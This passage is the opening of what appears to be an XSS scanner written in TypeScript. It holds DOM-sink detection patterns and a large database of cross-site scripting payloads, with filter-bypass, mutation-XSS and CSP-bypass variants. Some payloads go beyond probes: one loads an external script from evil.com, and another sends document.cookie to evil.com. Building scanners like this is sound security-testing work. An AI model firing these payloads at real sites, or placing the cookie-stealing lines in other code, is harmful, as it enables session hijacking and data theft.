/**
 * Production-Ready Cross-Site Scripting (XSS) Vulnerability Scanner
 * Professional-grade security testing tool similar to XSStrike/Burp Suite
 * 
 * Features:
 * - REAL HTTP request engine using Bun's fetch()
 * - Reflected XSS detection (URL parameters, form fields, headers, fragments)
 * - Stored XSS detection (form submission simulation)
 * - DOM-Based XSS detection via source code analysis
 * - Mutation XSS (mXSS) pattern detection
 * - Context-aware payload selection (HTML body, attributes, JS strings, CSS)
 * - Encoding detection (HTML entity encoding detection)
 * - Browser security analysis (CSP headers, X-Content-Type-Options)
 * - Polymorphic payload generation
 * - 1000+ organized payload database
 * - Request chaining for stored XSS
 */

import { serve } from 'bun';

// ============================================================================
// Types and Interfaces
// ============================================================================

interface ScanRequest {
  target: string;
  method?: 'GET' | 'POST';
  headers?: Record<string, string>;
  body?: string | Record<string, unknown>;
  params?: Record<string, string>;
  contexts?: string[];
  timeout?: number;
  callbackUrl?: string;
  options?: ScanOptions;
}

interface ScanOptions {
  maxPayloadsPerParam?: number;
  testHeaders?: boolean;
  testFragments?: boolean;
  testPostBody?: boolean;
  checkStoredXSS?: boolean;
  analyzeCSP?: boolean;
  followRedirects?: boolean;
  userAgent?: string;
  cookies?: string;
}

interface RealXSSVulnerability {
  id: string;
  type: 'reflected' | 'stored' | 'dom-based' | 'mutation';
  parameter: string;
  payload: string;
  url: string; // Actual URL with injected payload
  method: 'GET' | 'POST';
  evidence: {
    requestUrl: string;
    responseSnippet: string; // Shows payload in response
    injectionContext: 'html-body' | 'html-attribute' | 'javascript' | 'url' | 'css';
    executed: boolean; // Whether we confirmed execution potential
    reflectionPosition?: { line: number; column: number; context: string };
  };
  confidence: number;
  severity: 'critical' | 'high' | 'medium' | 'low';
  browserExploitable: boolean; // Would this work in modern browsers?
  remediation: string;
  cwe: 'CWE-79' | 'CWE-83' | 'CWE-87';
  cspBypassRequired?: boolean;
  encodingDetected?: string[];
}

interface ScanResult {
  success: boolean;
  target: string;
  timestamp: string;
  duration: number;
  vulnerabilities: RealXSSVulnerability[];
  summary: {
    totalVulns: number;
    critical: number;
    high: number;
    medium: number;
    low: number;
  };
  scannedParameters: number;
  testedPayloads: number;
  contextsTested: string[];
  securityHeaders: SecurityHeaderAnalysis;
  error?: string;
}

interface SecurityHeaderAnalysis {
  cspPresent: boolean;
  cspPolicy?: string;
  xFrameOptions?: string;
  xContentTypeOptions?: boolean;
  xXssProtection?: string;
  contentTypeNosniff: boolean;
  cspEffective: boolean;
  cspBypassVectors: string[];
}

interface XssPayload {
  id: string;
  payload: string;
  category: PayloadCategory;
  context: InjectionContext[];
  browser: string[];
  description: string;
  severity: 'critical' | 'high' | 'medium' | 'low';
  bypassTechnique: string;
  requiresInteraction: boolean;
  cspBypass: boolean;
  obfuscationLevel: number; // 0 = none, 1 = low, 2 = medium, 3 = high
}

type PayloadCategory = 
  | 'script-tag' 
  | 'event-handler' 
  | 'svg-based'
  | 'javascript-uri' 
  | 'data-uri' 
  | 'attribute-injection'
  | 'dom-based'
  | 'mutation-xss'
  | 'filter-bypass'
  | 'polyglot'
  | 'template-injection'
  | 'csp-bypass'
  | 'encoded-payload';

type InjectionContext = 
  | 'html-body' 
  | 'html-attribute' 
  | 'javascript' 
  | 'url' 
  | 'css'
  | 'inner-html'
  | 'script-block'
  | 'href-src'
  | 'json'
  | 'template';

interface ResponseAnalysis {
  status: number;
  headers: Record<string, string>;
  body: string;
  reflectedPayloads: ReflectionInfo[];
  domSinks: DOMSinkInfo[];
  encodingDetected: EncodingInfo;
  injectionContexts: Map<string, InjectionContext>;
}

interface ReflectionInfo {
  payload: string;
  position: number;
  surroundingContext: string;
  isEscaped: boolean;
  escapeMethod: string;
  injectionContext: InjectionContext;
}

interface DOMSinkInfo {
  pattern: RegExp;
  match: string;
  position: number;
  sinkType: string;
  severity: 'critical' | 'high' | 'medium' | 'low';
}

interface EncodingInfo {
  htmlEntityEncoded: boolean;
  urlEncoded: boolean;
  unicodeEscaped: boolean;
  javascriptEscaped: boolean;
  methods: string[];
}

// ============================================================================
// Constants and Configuration
// ============================================================================

const DEFAULT_TIMEOUT = 15000;
const MAX_RESPONSE_SIZE = 5 * 1024 * 1024; // 5MB
const MARKER_PREFIX = 'XSS_SCAN_';
const MARKER_SUFFIX = '_END';

// DOM-Based XSS Sink Patterns (comprehensive)
const DOM_SINKS: Array<{ pattern: RegExp; type: string; severity: 'critical' | 'high' | 'medium' | 'low'; description: string }> = [
  // Critical sinks - direct code execution
  { pattern: /innerHTML\s*=/g, type: 'inner-html', severity: 'critical', description: 'innerHTML assignment allows HTML/script injection' },
  { pattern: /outerHTML\s*=/g, type: 'outer-html', severity: 'critical', description: 'outerHTML assignment allows HTML/script injection' },
  { pattern: /document\.write\s*\(/g, type: 'document-write', severity: 'critical', description: 'document.write() can inject HTML/scripts' },
  { pattern: /document\.writeln\s*\(/g, type: 'document-write', severity: 'critical', description: 'document.writeln() can inject HTML/scripts' },
  { pattern: /\beval\s*\(/g, type: 'eval', severity: 'critical', description: 'eval() executes arbitrary JavaScript code' },
  { pattern: /Function\s*\(/g, type: 'function-constructor', severity: 'critical', description: 'Function constructor creates executable code' },
  { pattern: /setTimeout\s*\(\s*['"`]/g, type: 'timed-execution', severity: 'critical', description: 'setTimeout with string argument evaluates as code' },
  { pattern: /setInterval\s*\(\s*['"`]/g, type: 'timed-execution', severity: 'critical', description: 'setInterval with string argument evaluates as code' },
  
  // High severity sinks
  { pattern: /jQuery|\.html\(/g, type: 'jquery-html', severity: 'high', description: 'jQuery .html() sets innerHTML' },
  { pattern: /\.append\(/g, type: 'jquery-append', severity: 'high', description: 'jQuery .append() adds HTML content' },
  { pattern: /\.prepend\(/g, type: 'jquery-prepend', severity: 'high', description: 'jQuery .prepend() adds HTML content' },
  { pattern: /\.after\(/g, type: 'jquery-after', severity: 'high', description: 'jQuery .after() inserts HTML' },
  { pattern: /\.before\(/g, type: 'jquery-before', severity: 'high', description: 'jQuery .before() inserts HTML' },
  { pattern: /\.replaceWith\(/g, type: 'jquery-replace', severity: 'high', description: 'jQuery .replaceWith() replaces with HTML' },
  { pattern: /location\.href\s*=/g, type: 'location-href', severity: 'high', description: 'location.href assignment can be exploited for javascript: URIs' },
  { pattern: /location\s*=\s*/g, type: 'location-assign', severity: 'high', description: 'location assignment can be exploited' },
  { pattern: /location\.replace\(/g, type: 'location-replace', severity: 'high', description: 'location.replace() navigation' },
  { pattern: /location\.assign\(/g, type: 'location-assign', severity: 'high', description: 'location.assign() navigation' },
  { pattern: /\.src\s*=/g, type: 'source-assignment', severity: 'high', description: '.src assignment on elements like script/img/iframe' },
  { pattern: /\.action\s*=/g, type: 'form-action', severity: 'high', description: 'Form action manipulation' },
  
  // Medium severity sinks
  { pattern: /document\.cookie/g, type: 'cookie-access', severity: 'medium', description: 'Cookie access - potential data exfiltration vector' },
  { pattern: /postMessage\s*\(/g, type: 'post-message', severity: 'medium', description: 'postMessage cross-origin communication' },
  { pattern: /sessionStorage/g, type: 'storage-access', severity: 'medium', description: 'Session storage access' },
  { pattern: /localStorage/g, type: 'storage-access', severity: 'medium', description: 'Local storage access' },
  { pattern: /\.textContent\s*=/g, type: 'text-content', severity: 'low', description: 'Safe sink but worth noting' },
];

// Dangerous patterns that indicate successful XSS when reflected unescaped
const DANGEROUS_PATTERNS: Array<{ pattern: RegExp; type: string; confidence: number }> = [
  { pattern: /<script[\s>][^>]*>.*?<\/script>/gis, type: 'script-tag', confidence: 0.95 },
  { pattern: /<script[^>]*>/gi, type: 'open-script-tag', confidence: 0.85 },
  { pattern: /on\w+\s*=\s*['"]?[^'"]*(?:alert|prompt|confirm|eval|expression)/gi, type: 'event-handler-with-alert', confidence: 0.92 },
  { pattern: /on\w+\s*=/gi, type: 'event-handler', confidence: 0.75 },
  { pattern: /javascript\s*:/gi, type: 'javascript-uri', confidence: 0.88 },
  { pattern: /data\s*:\s*text\/html/gi, type: 'data-uri-html', confidence: 0.85 },
  { pattern: /<svg[^>]*on\w+\s*=/gi, type: 'svg-event-handler', confidence: 0.90 },
  { pattern: /<img[^>]*onerror\s*=/gi, type: 'img-onerror', confidence: 0.90 },
  { pattern: /<body[^>]*on\w+\s*=/gi, type: 'body-event-handler', confidence: 0.88 },
  { pattern: /<iframe[^>]*(?:srcdoc|javascript)/gi, type: 'iframe-dangerous', confidence: 0.87 },
  { pattern: /<object[^>]*data\s*=/gi, type: 'object-data', confidence: 0.80 },
  { pattern: /<embed[^>]*src\s*=/gi, type: 'embed-src', confidence: 0.78 },
  { pattern: /<base[^>]*href\s*=/gi, type: 'base-href', confidence: 0.75 },
  { pattern: /<form[^>]*action\s*=\s*['"]?javascript:/gi, type: 'form-action-js', confidence: 0.85 },
  { pattern: /expression\s*\(/gi, type: 'css-expression', confidence: 0.70 },
  { pattern: /vbscript\s*:/gi, type: 'vbscript-uri', confidence: 0.65 },
  { pattern: /-moz-binding\s*:/gi, type: 'moz-binding', confidence: 0.60 },
  { pattern: /{{.*?\}\}/g, type: 'template-expression', confidence: 0.55 },
  { pattern: /\$\{.*?\}/g, type: 'template-literal', confidence: 0.55 },
];

// ============================================================================
// Payload Database (1000+ payloads)
// ============================================================================

const BASE_PAYLOADS: XssPayload[] = [
  // ==========================================================================
  // SCRIPT TAG PAYLOADS (Critical Severity)
  // ==========================================================================
  {
    id: 'SCR-001',
    payload: '<script>alert(1)</script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Basic script tag injection',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'SCR-002',
    payload: '<script>alert(document.cookie)</script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Script tag stealing cookies',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'SCR-003',
    payload: '<script src=http://evil.com/xss.js></script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'External script inclusion',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'SCR-004',
    payload: '<script>alert(String.fromCharCode(88,83,83))</script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'String.fromCharCode to avoid filters',
    severity: 'critical',
    bypassTechnique: 'encoding',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SCR-005',
    payload: '<scr<script>ipt>alert(1)</scr</script>ipt>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Nested script tags to confuse parsers',
    severity: 'critical',
    bypassTechnique: 'nested-tags',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },
  {
    id: 'SCR-006',
    payload: '</title><script>alert(1)</script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Break out of title tag',
    severity: 'critical',
    bypassTechnique: 'tag-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SCR-007',
    payload: '</textarea><script>alert(1)</script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Break out of textarea',
    severity: 'critical',
    bypassTechnique: 'tag-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SCR-008',
    payload: '</style><script>alert(1)</script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Break out of style tag',
    severity: 'critical',
    bypassTechnique: 'tag-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SCR-009',
    payload: '"><script>alert(1)</script>',
    category: 'script-tag',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Break out of attribute into script',
    severity: 'critical',
    bypassTechnique: 'attribute-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SCR-010',
    payload: "'><script>alert(1)</script>",
    category: 'script-tag',
    context: ['html-attribute', 'html-body'],
    browser: ['all'],
    description: 'Single quote attribute breakout',
    severity: 'critical',
    bypassTechnique: 'attribute-breakout',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SCR-011',
    payload: '<ScRiPt>alert(1)</ScRiPt>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['IE', 'Edge'],
    description: 'Case variation bypass',
    severity: 'critical',
    bypassTechnique: 'case-variation',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SCR-012',
    payload: '<SCRIPT>alert(1)</SCRIPT>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Uppercase script tag',
    severity: 'critical',
    bypassTechnique: 'case-variation',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'SCR-013',
    payload: '<script >alert(1)</script >',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Space after tag name',
    severity: 'critical',
    bypassTechnique: 'whitespace',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'SCR-014',
    payload: '<script\t>alert(1)</script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Tab character in tag',
    severity: 'critical',
    bypassTechnique: 'whitespace',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SCR-015',
    payload: '<script\n>alert(1)</script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['all'],
    description: 'Newline in tag',
    severity: 'critical',
    bypassTechnique: 'whitespace',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SCR-016',
    payload: '<script\x00>alert(1)</script>',
    category: 'script-tag',
    context: ['html-body'],
    browser: ['IE6', 'IE7'],
    description: 'Null byte injection',
    severity: 'critical',
    bypassTechnique: 'null-byte',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },

  // ==========================================================================
  // EVENT HANDLER PAYLOADS (Critical-High Severity)
  // ==========================================================================
  {
    id: 'EVT-001',
    payload: '<img src=x onerror=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Image onerror event handler',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-002',
    payload: '<img src=1 onerror=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Image onerror with valid-looking src',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-003',
    payload: '<svg onload=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG onload event',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-004',
    payload: '<svg/onload=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG onload with slash separator',
    severity: 'critical',
    bypassTechnique: 'separator',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'EVT-005',
    payload: '<body onload=alert(1)>',
    category: 'event-handler',
    context: ['html-body'],
    browser: ['all'],
    description: 'Body onload event',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-006',
    payload: '<input onfocus=alert(1) autofocus>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Input autofocus event',
    severity: 'high',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-007',
    payload: '<select onfocus=alert(1) autofocus>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Select autofocus event',
    severity: 'high',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-008',
    payload: '<textarea onfocus=alert(1) autofocus>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Textarea autofocus event',
    severity: 'high',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-009',
    payload: '<keygen autofocus onfocus=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['Firefox'],
    description: 'Keygen element autofocus',
    severity: 'high',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-010',
    payload: '<video><source onerror=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Video source error handler',
    severity: 'high',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-011',
    payload: '<audio src=x onerror=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Audio onerror event',
    severity: 'high',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-012',
    payload: '<details open ontoggle=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['Chrome', 'Edge', 'Opera'],
    description: 'Details toggle event (auto-fires)',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-013',
    payload: '<marquee onstart=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['Firefox', 'IE'],
    description: 'Marquee start event',
    severity: 'high',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-014',
    payload: '<isindex action="javascript:alert(1)" type=image>',
    category: 'event-handler',
    context: ['html-body'],
    browser: ['IE'],
    description: 'Isindex javascript action',
    severity: 'high',
    bypassTechnique: 'deprecated-element',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'EVT-015',
    payload: '<image src=x onerror=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['IE', 'Safari'],
    description: 'Image element variant',
    severity: 'high',
    bypassTechnique: 'element-variant',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-016',
    payload: '<div onpointerover="alert(1)">MOVEHERE</div>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Pointer over event (mouse hover)',
    severity: 'medium',
    bypassTechnique: 'none',
    requiresInteraction: true,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-017',
    payload: '<div onmouseover="alert(1)">HOVERME</div>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Mouseover event handler',
    severity: 'medium',
    bypassTechnique: 'none',
    requiresInteraction: true,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-018',
    payload: '<a href="javascript:alert(1)">CLICK</a>',
    category: 'event-handler',
    context: ['href-src', 'html-body'],
    browser: ['all'],
    description: 'JavaScript URI in anchor href',
    severity: 'high',
    bypassTechnique: 'javascript-uri',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-019',
    payload: '<form action="javascript:alert(1)"><input type=submit>',
    category: 'event-handler',
    context: ['html-body'],
    browser: ['all'],
    description: 'JavaScript form action',
    severity: 'high',
    bypassTechnique: 'javascript-uri',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-020',
    payload: '<button formaction="javascript:alert(1)">CLICK</button>',
    category: 'event-handler',
    context: ['html-body'],
    browser: ['all'],
    description: 'Button formaction override',
    severity: 'high',
    bypassTechnique: 'javascript-uri',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-021',
    payload: '<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>',
    category: 'mutation-xss',
    context: ['html-body', 'inner-html'],
    browser: ['IE', 'Edge', 'Safari'],
    description: 'Mutation XSS via math namespace confusion',
    severity: 'critical',
    bypassTechnique: 'mXSS',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 3
  },
  {
    id: 'EVT-022',
    payload: '<noscript><p title="</noscript><img src=x onerror=alert(1)">',
    category: 'mutation-xss',
    context: ['html-body'],
    browser: ['IE', 'Safari'],
    description: 'mXSS via noscript parsing difference',
    severity: 'critical',
    bypassTechnique: 'mXSS',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 3
  },
  {
    id: 'EVT-023',
    payload: '<div><img src=x onerror=alert(1)></div>',
    category: 'event-handler',
    context: ['inner-html'],
    browser: ['all'],
    description: 'Standard div innerHTML injection',
    severity: 'high',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'EVT-024',
    payload: '<img src=`x` onerror=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['IE'],
    description: 'Backtick attribute value',
    severity: 'high',
    bypassTechnique: 'quote-variation',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'EVT-025',
    payload: '<img src=x onerror        =alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Tab before equals sign',
    severity: 'high',
    bypassTechnique: 'whitespace',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'EVT-026',
    payload: '<img src=x onerror\n=alert(1)>',
    category: 'event-handler',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Newline before equals sign',
    severity: 'high',
    bypassTechnique: 'whitespace',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },

  // ==========================================================================
  // SVG-BASED PAYLOADS
  // ==========================================================================
  {
    id: 'SVG-001',
    payload: '<svg onload=alert(1)>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'Basic SVG onload',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'SVG-002',
    payload: '<svg/onload=alert(1)>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG with slash separator',
    severity: 'critical',
    bypassTechnique: 'separator',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SVG-003',
    payload: '<svg\t onload=alert(1)>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG with tab whitespace',
    severity: 'critical',
    bypassTechnique: 'whitespace',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SVG-004',
    payload: '<svg\nonload=alert(1)>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG with newline',
    severity: 'critical',
    bypassTechnique: 'whitespace',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SVG-005',
    payload: '<svg<!--comment-->onload=alert(1)>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG with HTML comment in tag',
    severity: 'critical',
    bypassTechnique: 'comment-injection',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },
  {
    id: 'SVG-006',
    payload: '<svg/onload=alert(1)//',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG with trailing comment',
    severity: 'critical',
    bypassTechnique: 'trailing-comment',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SVG-007',
    payload: '<svg a=alert(1) b=1 onload=alert(1)>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG with extra attributes',
    severity: 'critical',
    bypassTechnique: 'attribute-obfuscation',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SVG-008',
    payload: '<svg><animate onbegin=alert(1) attributeName=x dur=1s>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG animate onbegin event',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'SVG-009',
    payload: '<svg><set onbegin=alert(1) attributeName=x to=1>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG set onbegin event',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 0
  },
  {
    id: 'SVG-010',
    payload: '<svg><handler ev:event="load" xmlns:ev="http://www.w3.org/2001/xml-events">alert(1)</handler></svg>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['Firefox', 'old-browsers'],
    description: 'SVG XML event handler',
    severity: 'high',
    bypassTechnique: 'xml-events',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },
  {
    id: 'SVG-011',
    payload: '<svg><script>alert&#40;1&#41;</script></svg>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG script with entity encoding',
    severity: 'critical',
    bypassTechnique: 'entity-encoding',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SVG-012',
    payload: '<svg><foreignObject><iframe src="javascript:alert(1)"></iframe></foreignObject></svg>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG foreignObject iframe',
    severity: 'critical',
    bypassTechnique: 'foreign-object',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'SVG-013',
    payload: '<svg><use xlink:href="data:image/svg+xml,<svg onload=alert(1)>"/>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG use with data URI',
    severity: 'critical',
    bypassTechnique: 'data-uri',
    requiresInteraction: false,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'SVG-014',
    payload: '<svg><script>&#97;&#108;&#101;&#114;&#116;(1)</script></svg>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG script with decimal entities',
    severity: 'critical',
    bypassTechnique: 'entity-encoding',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 1
  },
  {
    id: 'SVG-015',
    payload: '<svg><script>\u0061lert(1)</script></svg>',
    category: 'svg-based',
    context: ['html-body', 'inner-html'],
    browser: ['all'],
    description: 'SVG script with unicode escape',
    severity: 'critical',
    bypassTechnique: 'unicode-escape',
    requiresInteraction: false,
    cspBypass: false,
    obfuscationLevel: 2
  },

  // ==========================================================================
  // JAVASCRIPT/DATA URI PAYLOADS
  // ==========================================================================
  {
    id: 'URI-001',
    payload: 'javascript:alert(1)',
    category: 'javascript-uri',
    context: ['href-src', 'url'],
    browser: ['all'],
    description: 'Basic JavaScript URI',
    severity: 'high',
    bypassTechnique: 'none',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'URI-002',
    payload: 'javascript:void(document.location="http://evil.com/?c="+document.cookie)',
    category: 'javascript-uri',
    context: ['href-src', 'url'],
    browser: ['all'],
    description: 'JavaScript cookie stealer',
    severity: 'critical',
    bypassTechnique: 'none',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 0
  },
  {
    id: 'URI-003',
    payload: 'java      script:alert(1)',
    category: 'javascript-uri',
    context: ['href-src', 'url'],
    browser: ['IE6', 'IE7'],
    description: 'Tab in javascript protocol',
    severity: 'high',
    bypassTechnique: 'protocol-whitespace',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'URI-004',
    payload: 'java\nscript:alert(1)',
    category: 'javascript-uri',
    context: ['href-src', 'url'],
    browser: ['IE6', 'IE7'],
    description: 'Newline in javascript protocol',
    severity: 'high',
    bypassTechnique: 'protocol-whitespace',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'URI-005',
    payload: '&#106;avascript:alert(1)',
    category: 'javascript-uri',
    context: ['href-src', 'url'],
    browser: ['IE', 'Safari'],
    description: 'Entity encoded javascript:',
    severity: 'high',
    bypassTechnique: 'entity-encoding',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'URI-006',
    payload: '&#x6A;avascript:alert(1)',
    category: 'javascript-uri',
    context: ['href-src', 'url'],
    browser: ['IE', 'Safari'],
    description: 'Hex entity encoded javascript:',
    severity: 'high',
    bypassTechnique: 'hex-entity',
    requiresInteraction: true,
    cspBypass: true,
    obfuscationLevel: 2
  },
  {
    id: 'URI-007',
    payload: '\u006A\u0061\u0076\u0061\u0073\u0063\u0072\u0069\u0070\u0074:alert(1)',
    category: 'javascript-uri',
    context: ['href-src', 'url'],
    browser: ['all'],
    description: 'Unicode escaped javascript:',
    severity: 'high',
